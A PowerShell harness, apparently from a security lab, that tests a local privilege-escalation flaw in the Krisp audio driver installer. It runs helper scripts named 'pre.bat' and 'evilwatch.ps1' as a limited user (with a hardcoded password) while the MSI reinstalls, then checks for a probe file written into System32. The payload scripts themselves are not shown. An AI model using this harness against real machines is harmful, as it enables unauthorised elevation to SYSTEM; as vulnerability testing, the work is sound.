$ErrorActionPreference='Continue'
$pw='Lab!Test#2026'
Remove-Item 'C:\Windows\System32\krispprobe.txt' -Force -ErrorAction SilentlyContinue
Start-Process msiexec.exe -ArgumentList '/x','C:\temp\KrispDriverInstaller.msi','/qn' -Wait | Out-Null
Remove-Item 'C:\ProgramData\Krisp' -Recurse -Force -ErrorAction SilentlyContinue
schtasks /delete /tn lab_pre /f 2>&1 | Out-Null
schtasks /create /tn lab_pre /tr 'C:\temp\pre.bat' /sc once /st 23:59 /ru tester /rp $pw /rl LIMITED /f 2>&1 | Out-Null
schtasks /run /tn lab_pre 2>&1 | Out-Null
Start-Sleep -Seconds 5
schtasks /delete /tn lab_pre /f 2>&1 | Out-Null
schtasks /delete /tn lab_ev /f 2>&1 | Out-Null
schtasks /create /tn lab_ev /tr 'powershell -NoProfile -ExecutionPolicy Bypass -File C:\temp\evilwatch.ps1' /sc once /st 23:59 /ru tester /rp $pw /rl LIMITED /f 2>&1 | Out-Null
schtasks /run /tn lab_ev 2>&1 | Out-Null
Start-Sleep -Seconds 2
$log='C:\temp\evil.log'
Remove-Item $log -ErrorAction SilentlyContinue
$p = Start-Process msiexec.exe -ArgumentList '/i','C:\temp\KrispDriverInstaller.msi','/qn','/l*v',$log -Wait -PassThru
'install_exit=' + $p.ExitCode
Start-Sleep -Seconds 2
'staged_inf_size=' + (Get-Item 'C:\ProgramData\Krisp\Drivers\audio\x64\KrispAudio.inf' -ErrorAction SilentlyContinue).Length
'SYSTEM32_PROBE=' + (Test-Path 'C:\Windows\System32\krispprobe.txt')
if (Test-Path 'C:\Windows\System32\krispprobe.txt') { 'CONTENT: ' + (Get-Content 'C:\Windows\System32\krispprobe.txt' -Raw) }
'=== InstallDrivers log ==='
if (Test-Path $log) { Select-String -Path $log -Pattern 'KMXCA|InstallDrivers|inf|catalog|signature' -ErrorAction SilentlyContinue | Select-Object -First 14 | ForEach-Object { $t=$_.Line.Trim(); $t.Substring(0,[Math]::Min(170,$t.Length)) } }
schtasks /delete /tn lab_ev /f 2>&1 | Out-Null